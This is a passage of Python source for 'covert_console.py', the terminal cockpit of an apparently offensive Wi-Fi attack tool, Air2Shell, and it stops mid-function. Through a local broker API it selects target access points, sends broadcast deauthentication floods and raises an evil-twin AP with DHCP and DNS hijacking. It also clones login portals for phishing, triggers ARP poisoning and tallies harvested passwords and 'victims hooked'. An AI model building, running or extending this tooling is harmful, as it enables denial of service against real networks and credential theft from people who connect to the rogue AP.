#!/usr/bin/env python3
"""
covert_console.py - Tactical 3-Tier Wi-Fi Weapons Platform & SIGINT Cockpit for Air2Shell.

Hierarchical 3-Stage Attack Sequence:
  STAGE 1: ⌖ AIRBORNE RECON & SNIPER TARGETING (Passive Monitor Only - Zero RF Emission)
  STAGE 2: ⚡ SURGICAL DEAUTH & DISCONNECTION (RF Denial-of-Service / Severing)
  STAGE 3: ☠ ROGUE EVIL TWIN & HARVEST LURE (Rogue AP, DHCP Trap & Captive DNS Hijack)

Engineered with TrueColor Blood Crimson & Obsidian double-line aesthetics,
rock-solid alternate screen buffer canvas (zero flicker, zero runaway lines),
and single-keystroke combat hotkeys.
"""

from __future__ import annotations

import os
import sys
import json
import time
import shutil
import signal
import re
import urllib.request
import urllib.error
import select
from collections import deque
from typing import Dict, List, Any, Optional, Tuple

# Enable non-blocking keyboard input on POSIX
IS_POSIX = os.name == "posix"
if IS_POSIX:
    import tty
    import termios

# ================= PALETTE: DEEP OBSIDIAN, BLOOD CRIMSON & CYBERNETIC ACCENTS =================
RESET = "\033[0m"
BOLD = "\033[1m"
DIM = "\033[2m"
ITALIC = "\033[3m"
BLINK = "\033[5m"
REVERSE = "\033[7m"

FG_CRIMSON = "\033[38;2;255;30;66m"
FG_BLOOD = "\033[38;2;190;15;35m"
FG_CYAN = "\033[38;2;0;240;255m"
FG_ICE = "\033[38;2;140;225;255m"
FG_AMBER = "\033[38;2;255;176;0m"
FG_EMERALD = "\033[38;2;0;255;136m"
FG_PURPLE = "\033[38;2;180;110;255m"
FG_SLATE = "\033[38;2;75;90;115m"
FG_MUTED = "\033[38;2;45;55;75m"
FG_WHITE = "\033[38;2;240;245;255m"

ANSI_RE = re.compile(r'\x1b\[[0-9;]*[a-zA-Z]')


def visible_len(s: str) -> int:
    """Return visible width of string without ANSI escape sequences."""
    return len(ANSI_RE.sub('', s))


def fit_text(s: str, w: int) -> str:
    """Pad or truncate string to exactly w visible characters, preserving ANSI codes."""
    vl = visible_len(s)
    if vl > w:
        raw = ''
        cur = 0
        for part in re.split(r'(\x1b\[[0-9;]*[a-zA-Z])', s):
            if not part:
                continue
            if ANSI_RE.match(part):
                raw += part
            else:
                needed = w - cur
                if needed <= 0:
                    break
                raw += part[:needed]
                cur += len(part[:needed])
        return raw + RESET + ' ' * max(0, w - cur)
    return s + ' ' * max(0, w - vl)


_SPARK = "▁▂▃▄▅▆▇█"


def sparkline(vals, width: int = 24) -> str:
    """Render an iterable of numbers as a unicode sparkline."""
    seq = [v for v in list(vals)[-width:]]
    if not seq:
        return _SPARK[0]
    hi = max(seq) or 1
    return "".join(_SPARK[min(len(_SPARK) - 1, int((v / hi) * (len(_SPARK) - 1)))] for v in seq)


def clean_ssid(val: Any) -> str:
    """Decode raw hex SSIDs from tshark and strip invalid non-printable characters."""
    if not val:
        return ""
    val = str(val).strip()
    if len(val) >= 4 and len(val) % 2 == 0 and all(c in "0123456789abcdefABCDEF" for c in val):
        try:
            decoded = bytes.fromhex(val).decode("utf-8", errors="replace")
            if decoded and sum(32 <= ord(c) <= 126 for c in decoded) / len(decoded) > 0.7:
                val = decoded
        except Exception:
            pass
    val = "".join(c for c in val if 32 <= ord(c) <= 126)
    return val.strip()


# Common Hardware Vendor OUI Database
VENDOR_OUIS: Dict[str, str] = {
    "00:03:93": "Apple", "00:05:02": "Apple", "00:0a:27": "Apple", "00:0a:95": "Apple",
    "00:0d:93": "Apple", "00:10:fa": "Apple", "00:11:24": "Apple", "00:14:51": "Apple",
    "00:16:cb": "Apple", "00:17:f2": "Apple", "00:19:e3": "Apple", "00:1b:63": "Apple",
    "00:1c:b3": "Apple", "00:1d:4f": "Apple", "00:1e:52": "Apple", "00:1e:c2": "Apple",
    "00:1f:5b": "Apple", "3c:22:fb": "Apple", "5c:e9:1e": "Apple", "a4:83:e7": "Apple",
    "00:12:fb": "Samsung", "00:15:b9": "Samsung", "00:16:32": "Samsung", "00:17:c9": "Samsung",
    "00:1a:8a": "Samsung", "00:1d:25": "Samsung", "24:4b:fe": "Samsung", "34:23:87": "Samsung",
    "00:14:d1": "TP-Link", "50:c7:bf": "TP-Link", "e8:48:b8": "TP-Link", "ec:08:6b": "TP-Link",
    "00:1e:10": "Huawei", "00:25:68": "Huawei", "00:25:9e": "Huawei", "24:0b:c6": "Huawei",
    "00:09:b7": "Cisco", "00:0c:85": "Cisco", "00:12:44": "Cisco", "00:1a:2b": "Ubiquiti",
    "24:a4:3c": "Ubiquiti", "dc:9f:db": "Ubiquiti", "00:09:5b": "Netgear", "00:14:6c": "Netgear",
    "24:0a:c4": "Espressif", "30:ae:a4": "Espressif", "84:cc:a8": "Espressif",
    "b8:27:eb": "RaspberryPi", "dc:a6:32": "RaspberryPi", "e4:5f:01": "RaspberryPi",
    "00:13:02": "Intel", "00:15:00": "Intel", "00:16:6f": "Intel", "34:13:e8": "Intel",
}


def resolve_vendor(mac: str) -> str:
    clean = (mac or "").lower().replace("-", ":")
    prefix = clean[:8]
    return VENDOR_OUIS.get(prefix, "Generic")


class CovertConsole:
    def __init__(self, broker_url: str = "http://127.0.0.1:8080"):
        self.broker_url = broker_url.rstrip("/")
        self.running = True
        self.broker_online = True
        self.cursor_idx = 0
        self.locked_target: Optional[Dict[str, Any]] = None

        # Telemetry Cache
        self.ap_map: Dict[str, Dict[str, Any]] = {}
        self.modules: Dict[str, Dict[str, Any]] = {}
        self.events: deque = deque(maxlen=40)
        self.campaign: Dict[str, Any] = {"state": "idle"}
        self.config: Dict[str, Any] = {}
        self.harvested_creds: List[Dict[str, Any]] = []
        self.last_poll = 0.0
        self.status_msg = "AIRSPACE RECON STANDBY // SELECT TARGET WITH [SPACE]"
        self.status_level = "info"
        self.burst_pps = 0
        self.fps_hist: deque = deque(maxlen=28)
        self.last_victim_alert: Optional[Dict[str, Any]] = None
        self.victim_count = 0

        # Termios original settings
        self.old_termios = None

    def _api_get(self, path: str, timeout: float = 0.8) -> Optional[Any]:
        url = f"{self.broker_url}{path}"
        try:
            req = urllib.request.Request(url, method="GET")
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                data = resp.read()
                return json.loads(data.decode("utf-8", errors="replace")) if data else {}
        except Exception:
            return None

    def _api_post(self, path: str, payload: Optional[Dict[str, Any]] = None, timeout: float = 1.0) -> Optional[Any]:
        url = f"{self.broker_url}{path}"
        data = json.dumps(payload or {}).encode("utf-8")
        try:
            req = urllib.request.Request(url, data=data, headers={"Content-Type": "application/json"}, method="POST")
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                raw = resp.read()
                return json.loads(raw.decode("utf-8", errors="replace")) if raw else {}
        except Exception:
            return None

    def poll_telemetry(self):
        now = time.time()
        if now - self.last_poll < 0.35:
            return
        self.last_poll = now

        # Poll Modules & Health
        mods = self._api_get("/api/modules")
        if mods is None:
            self.broker_online = False
            self.status_msg = "DAEMON OFFLINE // START AIR2SHELL BROKER"
            self.status_level = "crit"
        else:
            self.broker_online = True
            if "modules" in mods:
                self.modules = {m["module_id"]: m for m in mods["modules"]}

        # Poll Config
        cfg = self._api_get("/api/config")
        if cfg and isinstance(cfg, dict):
            self.config = cfg
            # If target saved in config, sync locked_target
            if not self.locked_target and cfg.get("TARGET_BSSID") and cfg.get("TARGET_BSSID") != "UNSET":
                bssid = cfg["TARGET_BSSID"].lower()
                self.locked_target = {
                    "bssid": bssid,
                    "ssid": clean_ssid(cfg.get("TARGET_SSID", "<UNSET>")),
                    "channel": cfg.get("TARGET_CHANNEL", "6"),
                    "rssi": -55,
                    "vendor": resolve_vendor(bssid),
                }

        # Poll Harvested Credentials
        creds = self._api_get("/api/dns/submissions")
        if creds and "submissions" in creds:
            self.harvested_creds = creds["submissions"]

        # Poll Snapshot Events
        snap = self._api_get("/api/snapshot")
        if snap and "events" in snap:
            for ev in snap["events"]:
                self._handle_event(ev)

        # Poll Campaign Status
        camp = self._api_get("/api/campaign/status")
        if camp and isinstance(camp, dict):
            self.campaign = camp

    def _handle_event(self, ev: Dict[str, Any]):
        evt_type = ev.get("event")
        # Ingest Airborne Metrics
        if evt_type == "airborne_metrics":
            bssid = (ev.get("bssid") or "").lower()
            if bssid and bssid != "broadcast/unknown":
                curr = self.ap_map.get(bssid, {})
                raw_ssid = ev.get("ssid")
                cleaned = clean_ssid(raw_ssid)
                if not cleaned or "\\x00" in cleaned:
                    ssid = curr.get("ssid") or "<HIDDEN>"
                else:
                    ssid = cleaned
                ch = str(ev.get("channel") or curr.get("channel") or "?")
                rssi = ev.get("rssi_avg_dbm")
                if rssi is None:
                    rssi = curr.get("rssi", -80)
                fps = ev.get("frames_per_sec", 0)
                
                self.ap_map[bssid] = {
                    "bssid": bssid,
                    "ssid": ssid,
                    "channel": ch,
                    "rssi": int(rssi),
                    "fps": fps,
                    "vendor": resolve_vendor(bssid),
                    "last_seen": time.time(),
                }
            if ev.get("frames_per_sec"):
                self.burst_pps = max(self.burst_pps, int(ev["frames_per_sec"]))

        # Victim Associated to Rogue AP
        elif evt_type in ("dhcp_lease", "victim_associated") or "lease" in str(ev).lower():
            self.victim_count += 1
            self.events.appendleft({
                "ts": time.strftime("%H:%M:%S"),
                "tag": "VICTIM_PWN",
                "color": FG_EMERALD,
                "text": f"ROGUE AP HOOKED CLIENT: IP={ev.get('client_ip','?')} MAC={ev.get('client_mac','?')}",
            })
            if IS_POSIX:
                sys.stdout.write("\a")

        # Deauth frames transmitted
        elif evt_type in ("deauth_tx", "frame_injected"):
            self.events.appendleft({
                "ts": time.strftime("%H:%M:%S"),
                "tag": "DEAUTH_TX",
                "color": FG_CRIMSON,
                "text": f"SEVER INJECTION: {ev.get('count', 64)} frames -> {ev.get('target', 'BROADCAST')}",
            })

        # Captured Credentials via DNS Stepper
        elif evt_type in ("dns_page_submission", "credential_harvested"):
            data = ev.get("data", {})
            user_val = data.get("email") or data.get("username") or data.get("user") or "unknown"
            self.events.appendleft({
                "ts": time.strftime("%H:%M:%S"),
                "tag": "CRED_STOLEN",
                "color": FG_EMERALD,
                "text": f"HARVESTED CREDENTIALS: user='{user_val}' pass='••••••••' from {ev.get('client_ip','?')}",
            })

        # DNS Hijack
        elif evt_type in ("dns_query", "dns_spoof"):
            self.events.appendleft({
                "ts": time.strftime("%H:%M:%S"),
                "tag": "DNS_HIJACK",
                "color": FG_PURPLE,
                "text": f"PORT 53 SPOOF: {ev.get('query','?')} -> REDIRECTED TO ROGUE PORTAL",
            })

    def lock_target(self):
        """Lock sniper crosshair on currently highlighted AP."""
        aps = list(self.ap_map.values())
        if not aps or self.cursor_idx >= len(aps):
            self.status_msg = "ERR: NO TARGET SELECTED UNDER CURSOR"
            self.status_level = "warn"
            return
        target = aps[self.cursor_idx]
        self.locked_target = target
        bssid = target["bssid"]
        ssid = clean_ssid(target["ssid"])
        ch = str(target["channel"])

        # Commit target to system config so Stage 2 & 3 sync automatically
        self._api_post("/api/config", {
            "TARGET_BSSID": bssid,
            "TARGET_SSID": ssid,
            "TARGET_CHANNEL": ch
        })
        self.status_msg = f"⌖ SNIPER LOCKED: '{ssid}' [{bssid}] CH {ch} (STAGES 2 & 3 ARMED)"
        self.status_level = "crit"

    def toggle_stage1_recon(self):
        """Toggle Stage 1: Passive Recon & Spectrum Monitor."""
        is_running = (self.modules.get("dsp_stream", {}).get("running") or self.modules.get("wifi_stream", {}).get("running"))
        if is_running:
            self._api_post("/api/modules/dsp_stream/stop")
            self._api_post("/api/modules/wifi_stream/stop")
            self.status_msg = "STAGE 1: PASSIVE RECON STANDBY (EMISSION OFF)"
        else:
            self._api_post("/api/modules/wifi_stream/start")
            self._api_post("/api/modules/dsp_stream/start")
            self.status_msg = "STAGE 1: PASSIVE RECON ACTIVE (PROMISCUOUS LISTENING)"

    def toggle_stage2_deauth(self):
        """Toggle Stage 2: Surgical Deauth Disconnection Injection."""
        if not self.locked_target:
            self.status_msg = "LOCK TARGET FIRST IN STAGE 1 (PRESS SPACE)"
            self.status_level = "warn"
            return
        running = (self.modules.get("lab_demo", {}).get("running") or self.modules.get("frame_runner", {}).get("running"))
        if running:
            self._api_post("/api/modules/lab_demo/stop")
            self._api_post("/api/modules/frame_runner/stop")
            self.status_msg = "STAGE 2: DEAUTH CEASE FIRE (INJECTION HALTED)"
        else:
            payload = {
                "TARGET_BSSID": self.locked_target["bssid"],
                "TARGET_CHANNEL": str(self.locked_target["channel"]),
                "TARGET_SSID": self.locked_target["ssid"]
            }
            self._api_post("/api/modules/lab_demo/start", payload)
            self.status_msg = f"STAGE 2: LETHAL DEAUTH FIRING ON {self.locked_target['bssid']} (CH {self.locked_target['channel']})"
            self.status_level = "crit"

    def toggle_stage3_eviltwin(self):
        """Toggle Stage 3: Rogue Evil Twin AP + DHCP Lure + DNS Hijack."""
        if not self.locked_target:
            self.status_msg = "LOCK TARGET FIRST IN STAGE 1 (PRESS SPACE)"
            self.status_level = "warn"
            return
        running = self.modules.get("evil_twin", {}).get("running")
        if running:
            self._api_post("/api/modules/evil_twin/stop")
            self._api_post("/api/modules/dns_service/stop")
            self.status_msg = "STAGE 3: ROGUE AP & DNS LURE DISARMED"
        else:
            payload = {
                "TARGET_SSID": self.locked_target["ssid"],
                "TARGET_CHANNEL": str(self.locked_target["channel"])
            }
            self._api_post("/api/modules/evil_twin/start", payload)
            self._api_post("/api/modules/dns_service/start")
            self.status_msg = f"STAGE 3: ROGUE AP ACTIVE // BROADCASTING '{self.locked_target['ssid']}' + DNS LURE"
            self.status_level = "crit"

    def toggle_kill_chain(self):
        """Full Automated 3-Stage Kill-Chain Synchronization."""
        if not self.locked_target:
            self.status_msg = "LOCK TARGET FIRST IN STAGE 1 (PRESS SPACE)"
            self.status_level = "warn"
            return
        state = self.campaign.get("state", "idle")
        if state in ("recon", "isolate", "lure", "intercept", "harvest"):
            self._api_post("/api/campaign/abort")
            self.status_msg = "KILL-CHAIN CAMPAIGN ABORTED"
        else:
            self._api_post("/api/campaign/start", {
                "bssid": self.locked_target["bssid"],
                "ssid": self.locked_target["ssid"],
                "channel": str(self.locked_target["channel"])
            })
            self.status_msg = "KILL-CHAIN CAMPAIGN INITIATED (SYNCHRONIZING STAGES 1 -> 2 -> 3)"
            self.status_level = "crit"

    def disarm_all(self):
        """Immediate Complete System Disarm & Network Restoration."""
        self._api_post("/api/system/disarm")
        self._api_post("/api/campaign/abort")
        self.status_msg = "DISARM COMPLETE: ALL OFFENSIVE DAEMONS KILLED & NETWORK FULLY RESTORED"
        self.status_level = "info"

    def clone_portal(self):
        """Interactive Portal Cloner Modal."""
        sys.stdout.write("\033[?25h\033[38;2;0;240;255m\n=== DYNAMIC SITE CLONER & ADAPTIVE STEPPER INJECTOR ===\033[0m\n")
        sys.stdout.write("Enter URL to clone (or press ENTER to cancel): ")
        sys.stdout.flush()
        if IS_POSIX and self.old_termios:
            try:
                fd = sys.stdin.fileno()
                termios.tcsetattr(fd, termios.TCSADRAIN, self.old_termios)
            except Exception:
                pass
        try:
            target_url = sys.stdin.readline().strip()
        except Exception:
            target_url = ""
        finally:
            if IS_POSIX:
                try:
                    fd = sys.stdin.fileno()
                    tty.setcbreak(fd)
                except Exception:
                    pass
            sys.stdout.write("\033[?25l")
            sys.stdout.flush()

        if not target_url:
            self.status_msg = "PORTAL CLONER CANCELLED"
            self.status_level = "info"
            return

        self.status_msg = f"CLONING {target_url[:28]}... ANALYZING STEPPER FLOW"
        self.render()
        res = self._api_post("/api/dns/clone", {"url": target_url})
        if res and res.get("ok"):
            dom = res.get("domain", "")
            flow = res.get("flow_type", "SINGLE_STEP")
            self.status_msg = f"CLONED [{flow[:15]}]: '{res.get('title','')[:14]}' [{dom}] -> DNS INJECTED"
            self.status_level = "crit"
            self._api_post("/api/modules/dns_service/start")
        else:
            self.status_msg = f"CLONE FAILED: {(res or {}).get('error', 'Network error')}"
            self.status_level = "warn"

    def toggle_arp_poison(self):
        """Toggle L2 Toxic ARP Interceptor."""
        hosts_info = self._api_get("/api/arp/hosts") or {}
        if hosts_info.get("poisoning"):
            self._api_post("/api/arp/poison", {"action": "stop"})
            self.status_msg = "ARP TOXIC POISON: DISARMED & HEALED"
        else:
            self._api_post("/api/arp/scan")
            self.status_msg = "TRIGGERED /24 SUBNET SWEEP // PRESS [A] IN 2s TO POISON"

    def render(self):
        cols, rows = shutil.get_terminal_size((110, 28))
        if cols < 70 or rows < 16:
            warn = f"\033[H\033[2J{FG_CRIMSON}{BOLD}[!] TERMINAL TOO SMALL ({cols}x{rows}){RESET}\n{FG_WHITE}Resize terminal window to >= 70 cols x 16 rows.{RESET}\n"
            sys.stdout.write(warn)
            sys.stdout.flush()
            return

        lines: List[str] = []
        inner_w = cols - 2

        # Status inspection
        stage1_active = bool(self.modules.get("dsp_stream", {}).get("running") or self.modules.get("wifi_stream", {}).get("running"))
        stage2_active = bool(self.modules.get("lab_demo", {}).get("running") or self.modules.get("frame_runner", {}).get("running"))
        stage3_active = bool(self.modules.get("evil_twin", {}).get("running"))
        camp_active = self.campaign.get("state") not in ("idle", "complete", "aborted", None)

        # ---------------- 0. TOP WEAPONS HEADER ----------------
        lines.append(f"{FG_CRIMSON}{BOLD}╔{'═' * inner_w}╗{RESET}")
        
        tgt_ssid_clean = clean_ssid(self.locked_target["ssid"]) if self.locked_target else ""
        lock_status = f"{FG_CRIMSON}{BOLD}[STATUS: ⌖ LOCKED ({tgt_ssid_clean[:14]})]{RESET}" if self.locked_target else f"{FG_SLATE}[STATUS: ○ SEARCHING AIRSPACE]{RESET}"
        hdr_title = f" {FG_CRIMSON}{BOLD}[☠ AIR2SHELL // CLASSIFIED AIRBORNE RF WEAPONS PLATFORM]{RESET}  {lock_status}"
        lines.append(f"{FG_CRIMSON}║{RESET}{fit_text(hdr_title, inner_w)}{FG_CRIMSON}║\033[K{RESET}")
        
        mon = self.config.get("MON_IFACE", "mon0")
        lab_if = self.config.get("LAB_IFACE", "wlan0")
        threat_tag = f"{FG_CRIMSON}{BOLD}DEFCON-1 (LETHAL ENGAGED){RESET}" if (stage2_active or stage3_active) else f"{FG_CYAN}DEFCON-4 (PASSIVE RECON){RESET}"
        total_fps = int(sum((a.get("fps", 0) or 0) for a in self.ap_map.values()))
        if stage2_active and self.burst_pps:
            total_fps = max(total_fps, int(self.burst_pps))
        self.fps_hist.append(total_fps)
        rf_spark = sparkline(self.fps_hist)
        hdr_meta = f" {FG_SLATE}HARDWARE: {FG_WHITE}{lab_if}{RESET} {FG_SLATE}(MON: {FG_CYAN}{mon}{RESET}{FG_SLATE}) │ BROKER: {FG_WHITE}{self.broker_url}{RESET} │ RF: {FG_CYAN}{rf_spark}{RESET} {FG_WHITE}{total_fps}{RESET}{FG_SLATE}f/s │ THREAT: {threat_tag} │ TIME: {FG_SLATE}{time.strftime('%H:%M:%S UTC', time.gmtime())}{RESET}"
        lines.append(f"{FG_CRIMSON}║{RESET}{fit_text(hdr_meta, inner_w)}{FG_CRIMSON}║\033[K{RESET}")

        # ---------------- 1. STAGE 1: RECON & SNIPER TARGETING ----------------
        lines.append(f"{FG_CRIMSON}╠{'═' * inner_w}╣{RESET}")
        st1_tag = f"{FG_EMERALD}{BOLD}[● RECON ACTIVE]{RESET}" if stage1_active else f"{FG_SLATE}[○ RECON STANDBY (PRESS 1)]{RESET}"
        st1_header = f" {FG_CYAN}{BOLD}[STAGE 1: ⌖ AIRBORNE RECON & SNIPER TARGETING // PASSIVE SILENT MONITOR]{RESET} {st1_tag}"
        lines.append(f"{FG_CRIMSON}║{RESET}{fit_text(st1_header, inner_w)}{FG_CRIMSON}║\033[K{RESET}")

        aps = list(self.ap_map.values())
        # Dynamically scale target count based on terminal height
        max_target_display = max(3, min(14, (rows - 24)))
        
        if aps:
            self.cursor_idx = max(0, min(len(aps) - 1, self.cursor_idx))
        else:
            self.cursor_idx = 0

        target_display_count = min(len(aps) if aps else 1, max_target_display)
        scroll_start = 0
        if self.cursor_idx >= target_display_count:
            scroll_start = self.cursor_idx - target_display_count + 1

        visible_aps = aps[scroll_start : scroll_start + target_display_count]
        if not visible_aps:
            empty_row = f"   {FG_MUTED}-- awaiting airborne signals (press [1] to activate passive spectrum recon) --{RESET}"
            lines.append(f"{FG_CRIMSON}║{RESET}{fit_text(empty_row, inner_w)}{FG_CRIMSON}║\033[K{RESET}")
        else:
            for i, ap in enumerate(visible_aps):
                idx_all = scroll_start + i
                is_cursor = (idx_all == self.cursor_idx)
                is_locked = bool(self.locked_target and self.locked_target.get("bssid") == ap["bssid"])

                ssid = (clean_ssid(ap.get("ssid")) or "<HIDDEN>")[:18]
                bssid = ap.get("bssid", "??:??:??:??:??:??")
                ch = str(ap.get("channel") or "?").rjust(2)
                rssi = ap.get("rssi", -80)

                # Cursor marker & row styling
                if is_cursor and is_locked:
                    pointer = f"{FG_CYAN}{BOLD}►{RESET}"
                    tag_box = f"{FG_CRIMSON}{BOLD}[LOCKED ⌖]{RESET}"
                    ssid_styled = f"\033[1;38;5;226m\033[48;5;236m{ssid:<18}{RESET}"
                elif is_cursor:
                    pointer = f"{FG_CYAN}{BOLD}►{RESET}"
                    tag_box = f"{FG_CYAN}{BOLD}[TARGET  ]{RESET}"
                    ssid_styled = f"\033[1;38;5;255m\033[48;5;236m{ssid:<18}{RESET}"
                elif is_locked:
                    pointer = " "
                    tag_box = f"{FG_CRIMSON}{BOLD}[LOCKED ⌖]{RESET}"
                    ssid_styled = f"{FG_CRIMSON}{BOLD}{ssid:<18}{RESET}"
                else:
                    pointer = " "
                    tag_box = f"{FG_SLATE}[TARGET  ]{RESET}"
                    ssid_styled = f"{FG_WHITE}{ssid:<18}{RESET}"

                # Solid Block Signal Bar (e.g. 10 chars: ██████░░░░)
                norm = max(0, min(10, int((rssi + 95) / 4.0)))
                r_col = FG_EMERALD if rssi >= -65 else (FG_AMBER if rssi >= -78 else FG_CRIMSON)
                bar = f"{r_col}{'█' * norm}{FG_MUTED}{'░' * (10 - norm)}{RESET}"
                vendor = ap.get("vendor", "Generic")[:12]
                fps = ap.get("fps", 0)
                rate_tag = f"{FG_CYAN}{fps:>3} f/s{RESET}" if fps > 0 else f"{FG_SLATE}  0 f/s{RESET}"

                t_row = f"  {pointer} {tag_box} {ssid_styled} {FG_SLATE}[{bssid}]{RESET} {FG_CYAN}CH {ch}{RESET} {r_col}{rssi:>3}dBm {bar} {rate_tag} {FG_MUTED}[{vendor}]{RESET}"
                lines.append(f"{FG_CRIMSON}║{RESET}{fit_text(t_row, inner_w)}{FG_CRIMSON}║\033[K{RESET}")

        # Spectrum Radar Row
        ch_activity: Dict[int, int] = {c: -95 for c in range(1, 14)}
        for ap in aps:
            try:
                c = int(ap.get("channel", 0))
                if 1 <= c <= 13:
                    ch_activity[c] = max(ch_activity[c], ap.get("rssi", -95))
            except Exception:
                pass
        radar_str = f"   {FG_SLATE}SPECTRUM RADAR:{RESET} "
        for c in range(1, 14):
            val = ch_activity[c]
            c_col = FG_CRIMSON if (self.locked_target and str(self.locked_target.get("channel")) == str(c)) else (FG_EMERALD if val >= -65 else (FG_AMBER if val >= -80 else FG_MUTED))
            blk = "██" if val >= -75 else ("▓▓" if val >= -85 else "░░")
            radar_str += f"{FG_SLATE}CH{c}:{c_col}{blk}{RESET} "
        lines.append(f"{FG_CRIMSON}║{RESET}{fit_text(radar_str, inner_w)}{FG_CRIMSON}║\033[K{RESET}")

        # ---------------- 2. STAGE 2: SURGICAL DEAUTH & DISCONNECTION ----------------
        lines.append(f"{FG_CRIMSON}╠{'═' * inner_w}╣{RESET}")
        st2_tag = f"{FG_CRIMSON}{BOLD}[● INJECTING DEAUTH (BURSTING)]{RESET}" if stage2_active else f"{FG_SLATE}[○ DEAUTH STANDBY (PRESS 2)]{RESET}"
        st2_header = f" {FG_CRIMSON}{BOLD}[STAGE 2: ⚡ SURGICAL DEAUTH & DISCONNECTION // RF DENIAL-OF-SERVICE]{RESET} {st2_tag}"
        lines.append(f"{FG_CRIMSON}║{RESET}{fit_text(st2_header, inner_w)}{FG_CRIMSON}║\033[K{RESET}")

        tgt_bssid = self.locked_target["bssid"] if self.locked_target else "<NO TARGET LOCKED>"
        tgt_ssid = clean_ssid(self.locked_target["ssid"]) if self.locked_target else "<LOCK WITH SPACE>"
        tgt_ch = self.locked_target["channel"] if self.locked_target else "-"

        d1 = f"   {FG_SLATE}TARGET AP     : {FG_WHITE}{BOLD}{tgt_bssid} ({tgt_ssid}){RESET}  {FG_SLATE}CHANNEL: {FG_CYAN}{tgt_ch}{RESET}  {FG_SLATE}TARGET CLIENT: {FG_WHITE}BROADCAST (ALL CLIENTS SEVERED){RESET}"
        pps = self.burst_pps if stage2_active else 0
        pps_bar = min(16, max(0, pps // 25))
        pps_gauge = f"{FG_CRIMSON}{'█' * pps_bar}{FG_MUTED}{'░' * (16 - pps_bar)}{RESET}"
        d2 = f"   {FG_SLATE}BURST RATE    : {FG_CRIMSON}{BOLD}{pps:>3} PPS {pps_gauge}{RESET}  {FG_SLATE}FRAME INJECTED: {FG_WHITE}802.11 Disassoc / Deauth (Code 7: Class 3 Non-Assoc){RESET}"
        lines.append(f"{FG_CRIMSON}║{RESET}{fit_text(d1, inner_w)}{FG_CRIMSON}║\033[K{RESET}")
        lines.append(f"{FG_CRIMSON}║{RESET}{fit_text(d2, inner_w)}{FG_CRIMSON}║\033[K{RESET}")

        # ---------------- 3. STAGE 3: ROGUE EVIL TWIN & HARVEST LURE ----------------
        lines.append(f"{FG_CRIMSON}╠{'═' * inner_w}╣{RESET}")
        st3_tag = f"{FG_AMBER}{BOLD}[● ROGUE AP ACTIVE & BROADCASTING]{RESET}" if stage3_active else f"{FG_SLATE}[○ ROGUE AP STANDBY (PRESS 3)]{RESET}"
        st3_header = f" {FG_AMBER}{BOLD}[STAGE 3: ☠ ROGUE EVIL TWIN & HARVEST LURE // CAPTIVE MITM TRAP]{RESET} {st3_tag}"
        lines.append(f"{FG_CRIMSON}║{RESET}{fit_text(st3_header, inner_w)}{FG_CRIMSON}║\033[K{RESET}")

        et1 = f"   {FG_SLATE}ROGUE BEACON  : {FG_AMBER}{BOLD}'{tgt_ssid}' (OPEN/UNENCRYPTED){RESET} {FG_SLATE}on{RESET} {FG_CYAN}CH {tgt_ch}{RESET} │ {FG_SLATE}DHCP SCOPE: {FG_WHITE}192.168.4.100 - 192.168.4.200{RESET}"
        dns_on = bool(self.modules.get("dns_service", {}).get("running"))
        dns_tag = f"{FG_PURPLE}{BOLD}[PORT 53 ACTIVE]{RESET} {FG_SLATE}All queries (*.com, *.net) -> {FG_WHITE}192.168.4.1:8080{RESET} {FG_SLATE}(Adaptive Stepper Active){RESET}" if dns_on else f"{FG_MUTED}[PORT 53 OFFLINE]{RESET}"
        et2 = f"   {FG_SLATE}DNS REDIRECT  : {dns_tag}"

        last_cred = "<NONE YET>"
        if self.harvested_creds:
            c = self.harvested_creds[-1].get("data", {})
            last_cred = c.get("email") or c.get("username") or c.get("user") or "<HIDDEN>"

        et3 = f"   {FG_SLATE}TRAP METRICS  : {FG_EMERALD}{BOLD}VICTIMS HOOKED: [ {self.victim_count} ]{RESET} │ {FG_CRIMSON}{BOLD}PASSWORDS HARVESTED: [ {len(self.harvested_creds)} ]{RESET} │ {FG_WHITE}LAST: {last_cred}{RESET}"
        lines.append(f"{FG_CRIMSON}║{RESET}{fit_text(et1, inner_w)}{FG_CRIMSON}║\033[K{RESET}")
        lines.append(f"{FG_CRIMSON}║{RESET}{fit_text(et2, inner_w)}{FG_CRIMSON}║\033[K{RESET}")
        lines.append(f"{FG_CRIMSON}║{RESET}{fit_text(et3, inner_w)}{FG_CRIMSON}║\033[K{RESET}")

        # ---------------- 4. INTERCEPTED TELEMETRY STREAM & INTEL DECK ----------------
        lines.append(f"{FG_CRIMSON}╠{'═' * inner_w}╣{RESET}")
        lines.append(f"{FG_CRIMSON}║{RESET}{fit_text(' ' + FG_PURPLE + BOLD + '[⚡ REAL-TIME INTERCEPTED TELEMETRY STREAM & ATTACK VECTOR DECK]' + RESET, inner_w)}{FG_CRIMSON}║\033[K{RESET}")

        # Remaining rows before action bar (action bar takes 3 lines: divider, bar, bottom border)
        rem = rows - len(lines) - 3

        # Display actual telemetry events first
        ev_to_show = min(len(self.events), max(2, rem // 2) if rem >= 6 else rem)
        ev_slice = list(self.events)[:ev_to_show]
        for ev in ev_slice:
            line_str = f"   {FG_SLATE}{ev['ts']}{RESET} {ev['color']}[{ev['tag']:<12}]{RESET} {FG_WHITE}{ev['text']}{RESET}"
            lines.append(f"{FG_CRIMSON}║{RESET}{fit_text(line_str, inner_w)}{FG_CRIMSON}║\033[K{RESET}")

        # If terminal is tall and there is ample space, display the Tactical Intel Deck
        space_left = rows - len(lines) - 3
        if space_left >= 5:
            tgt_vendor = self.locked_target.get("vendor", "Generic") if self.locked_target else "Generic"
            tgt_rssi = f"{self.locked_target.get('rssi', -75)} dBm" if self.locked_target else "-75 dBm"
            status_val = "HOOK ENGAGED" if stage3_active else "STANDBY"
            st_col = FG_EMERALD if stage3_active else FG_SLATE

            # Mathematically aligned to exactly 95 visible characters across all 5 lines
            deck_lines = [
                f"   {FG_CYAN}┌─── [RF TARGET INTELLIGENCE & SUBSYSTEM DIAGNOSTICS] {'─' * 37}┐{RESET}",
                f"   {FG_CYAN}│{RESET} {FG_SLATE}TARGET BSSID :{RESET} {FG_WHITE}{tgt_bssid:<17}{RESET} {FG_CYAN}│{RESET} {FG_SLATE}VENDOR:{RESET} {FG_ICE}{tgt_vendor:<18}{RESET} {FG_CYAN}│{RESET} {FG_SLATE}SIGNAL:{RESET} {FG_EMERALD}{tgt_rssi:<16}{RESET} {FG_CYAN}│{RESET}",
